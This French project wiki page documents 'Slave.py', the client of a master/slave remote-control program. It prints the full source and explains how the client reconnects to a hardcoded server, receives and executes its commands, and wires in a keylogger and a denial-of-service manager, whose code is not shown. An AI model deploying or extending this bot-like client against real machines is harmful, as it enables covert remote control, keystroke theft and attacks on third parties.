## Slave

Le fichier Slave est le "main" du programme client, esclave de la machine maitre. Il envoie des informations au [Master](https://github.com/etu40627/Projet-Janvier-2020/wiki/Master) et exécute les commandes envoyé par celui-ci

Tout d'abord, voici le fichier Slave.py dans son entièreté:

<details>
  <summary>Slave.py</summary>

  ```python
  import socket
import threading
import time

from managers import CommandsManager, CommunicationManager, DOSManager
from objects.KeyLogger import KeyLogger

HOST = '192.168.0.17'
PORT = 60000

delay = 0
connected = False

# We instantiate the socket
cli_sock = socket.socket()
# And use it to instantiate the comm manager
com_manager = CommunicationManager.CommunicationManager(cli_sock)
# And the command reader
command_reader = CommandsManager.CommandReader(cli_sock, KeyLogger(), com_manager)
# All of these instances are replaced by the right socket once the connection is established


# Info over periodic tasks found on:
# https://medium.com/greedygame-engineering/an-elegant-way-to-run-periodic-tasks-in-python-61b7c477b679
def check_for_connection():
    # Hook on global variables
    global connected, delay, com_manager, command_reader
    # We create an event that will try to connect to the server every 10 seconds only if the connection is not
    # already established
    ticker = threading.Event()
    # 'not connected' is here to check if the connection is not already established
    while not ticker.wait(delay) and not connected:
        # Once the conditions are met, we try to connect to the server
        establish_connection()
        # If the connection is successful, we start the receiver and sender threads
        if connected:
            threading.Thread(target=receiver, ).start()
            threading.Thread(target=sender, ).start()
            # We re-instantiate these objects with the newly acquired socket
            com_manager = CommunicationManager.CommunicationManager(cli_sock)
            command_reader = CommandsManager.CommandReader(cli_sock, KeyLogger(), com_manager)


def establish_connection():
    global cli_sock, connected, delay
    print("Attempting to connect to server...")
    try:
        cli_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        cli_sock.connect((HOST, PORT))
        connected = True
    except socket.error:
        print("Unable to connect to the server")
    finally:
        # We set the delay to 10 secs after the first attempt
        delay = 10


def receiver():
    global connected
    while True:
        try:
            msg = cli_sock.recv(1024)
            if not msg:
                print("Communication over")
                break
            print(time.ctime(), "Server:", msg.decode())
            command_reader.client_read_command(msg.decode())
        except socket.error:
            print("The communication has been stopped")
            break
    # If the loop has ben broken, we set the connected value to false
    connected = False
    # And start the check for connection function again
    check_for_connection()


def sender():
    global connected
    while True:
        msg = input(">>")
        if not msg:
            break
        if not connected:
            break
        com_manager.send_message(msg)


check_for_connection()
DOSManager.initialize_dos()

  ```
</details>

Il y a donc 4 fonctions principales qui seront expliquées

***

### establish_connection()

Cette fonction permet simplement d'établir la connexion avec le serveur via les sockets

```python
connected = True
```

En changeant la variable (global) connected à True, cela permet au reste du programme de savoir qu'une connexion a été établie

```python
delay = 10
```

Cette ligne permet de répéter cette fonction toutes les 10 secondes lorsque nécessaire en changeant la variable (global) à 10. Les détails de cette répétition sont expliqués plus loin

### check_for_connection()

Cette fonction est immédiatement appelée au lancement du programme et permet de **tenter** de se connecter au Master. Dans le cas ou la tentative échouerait, elle est répétée toutes les 10 secondes jusqu'à ce que le serveur réponde ou que le programme s'arrête

```python
ticker = threading.Event()
while not ticker.wait(delay) and not connected:
```

Ces lignes permettent de vérifier toutes les 10 secondes (via ticker.wait()) si le client a réussi à se connecté au serveur (via connected). Si ce n'est pas le cas, la fonction establish_connection() est appelée

```python
if connected:
    threading.Thread(target=receiver, ).start()
    threading.Thread(target=sender, ).start()
    com_manager = CommunicationManager.CommunicationManager(cli_sock)
    command_reader = CommandsManager.CommandReader(cli_sock, KeyLogger(), com_manager)
```

Si la connexion est établie, un nouveau thread est démarré pour le receiver() et le sender() et une instance de CommunicationManager et de CommandReader est créée avec les informations de cette nouvelle connexion

### receiver()

Cette fonction est démarrée lorsqu'une connexion est établie entre le Slave et le Master et persiste aussi longtemps que le programme fonctionne et que la connexion entre les 2 machines existe. Elle permet de récupérer et lire tous les messages envoyé par le serveur

```python
connected = False
check_for_connection()
```

Si il devait y avoir un problème de communication entre le serveur et le client, la boucle est interrompue et la variable 'connected' changée à 'False' afin que la fonction check_for_connection() puisse tenter à nouveau d'établir une nouvelle connexion entre le Master et le Slave

```python
command_reader.client_read_command(msg.decode())
```

'command_reader' ayant été instancié lors d'une connexion réussie, nous pouvons l'appelée afin d’interprété la commande envoyée

### sender()

Cette fonction a un fonctionnement identique à [celle du fichier Master](https://github.com/etu40627/Projet-Janvier-2020/wiki/Master)